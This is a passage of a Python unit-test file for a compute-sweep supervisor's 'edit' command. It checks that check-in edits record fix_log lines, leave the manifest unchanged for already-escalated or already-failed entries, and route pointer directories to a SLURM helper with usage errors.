        self.assertIsNone(checkin_guard.find_violation(f"{paths.RX_CMD} edit {' '.join(argv)}", "local"))
        with mock.patch.dict(os.environ, {"RX_LOCAL_CHECKIN": "1"}):
            rc, text = self.edit(d, *argv)
        self.assertEqual(0, rc, text)
        self.assertTrue(text.startswith("EDIT wait_memory id=e1 by=checkin applied crashed-e1-a1 held: "), text)
        self.assertIn("at least 100% free", text)
        item = self.items(d)["crashed-e1-a1"]
        self.assertEqual(
            ("checkin", 1.0, "stamp-1"), (item["wait_memory"]["by"], item["wait_memory"]["free"], item["handed_stamp"])
        )
        self.assertEqual([("checkin", "wait_memory")], [(f["by"], f["error_type"]) for f in self.fixes(d)])

    def test_escalate_on_an_escalated_entry_records_its_fix(self):
        """The pass escalates an unpatterned traceback itself and parks R1; the check-in's `edit escalate --fix
        "<root cause>"` then finds the entry escalated. The manifest is left as it is (status, attempts[]), and the
        --fix text is one fix_log line with the marker's `by`. No --fix, no line; the pass's own escalate onto an
        escalated entry stays silent; `fail` on a failed entry behaves the same."""
        d, sw, item = self.one([self.crashed("e1", TRACEBACK)])
        plan = triage.plan(sw, item)
        self.assertEqual((True, "e1 status=escalated"), local.apply(sw, plan))
        outbox.hand(sw, [outbox.mark(sw, item, kind="R1", guard=plan.guard)], "stamp-1", time.time())
        before = self.manifest_bytes(d)
        with mock.patch.dict(os.environ, {"RX_LOCAL_CHECKIN": "1"}):
            rc, text = self.edit(d, "escalate", "--id", "e1", "--fix", "off-by-one at t.py:3; see diagnosis_e1.md")
        self.assertEqual(
            (
                0,
                "EDIT escalate id=e1 by=checkin landed already escalated; the --fix text is a new fix_log.json line "
                "(resolved crashed-e1-a1 by=model)\n",
            ),
            (rc, text),
        )
        self.assertEqual(before, self.manifest_bytes(d), "status and attempts[] as they were")
        self.assertEqual(
            [
                ("tick", 2, "exit", 1, "escalated by the supervisor: no Tier-1 row matched the log tail"),
                ("checkin", 2, "exit", 1, "off-by-one at t.py:3; see diagnosis_e1.md"),
            ],
            [(f["by"], f["tier"], f["error_type"], f["attempt"], f["fix"]) for f in self.fixes(d)],
        )
        rc, text = self.edit(d, "escalate", "--id", "e1")
        self.assertEqual((0, "EDIT escalate id=e1 by=user landed already escalated\n"), (rc, text))
        self.assertEqual((True, "already escalated"), local.apply(sw, plan), "the pass's own escalate writes nothing")
        self.assertEqual(2, len(self.fixes(d)))
        self.assertEqual(0, self.edit(d, "fail", "--id", "e1", "--fix", "hopeless")[0])
        rc, text = self.edit(d, "fail", "--id", "e1", "--fix", "hopeless: the data is gone")
        self.assertEqual(
            (0, "EDIT fail id=e1 by=user landed already failed; the --fix text is a new fix_log.json line\n"), (rc, text)
        )
        self.assertEqual("hopeless: the data is gone", self.fixes(d)[-1]["fix"])

    def test_edit_slurm_dir_routes_to_the_helper(self):
        """An earlier version of this case only checked that a pointer dir was deferred while the SLURM
        backend was missing; now that the backend is on disk, a pointer dir routes
        `rx.py edit` to manifest_helper.py's verbs — a local-only verb or a `reset` without its `--sbatch`
        is a usage error (2), never a local manifest edit. The burst itself is test_slurm_backend's."""
        d = os.path.join(self.tmp.name, "mirror")
        os.makedirs(d)
        support.write_json(os.path.join(d, "pointer.json"), {"sweep_name": "m"})
        rc, text = self.edit(d, "reset", "--id", "e1")
        self.assertEqual((2, True), (rc, "--sbatch" in text), text)
        rc, text = self.edit(d, "drop-gpu", "--id", "e1", "--gpu", "0")
        self.assertEqual((2, True), (rc, "local-only" in text), text)
        rc, text = self.edit(d, "wait-memory", "--id", "e1", "--fix", "x")
        self.assertEqual((2, True), (rc, "local-only" in text), text)
        rc, text = self.edit(d, "--set", "max_per_gpu=1")
        self.assertEqual((2, True), (rc, "lives on the cluster" in text), text)
        self.assertEqual(["pointer.json"], os.listdir(d), "nothing was written to the mirror")


if __name__ == "__main__":
    unittest.main()
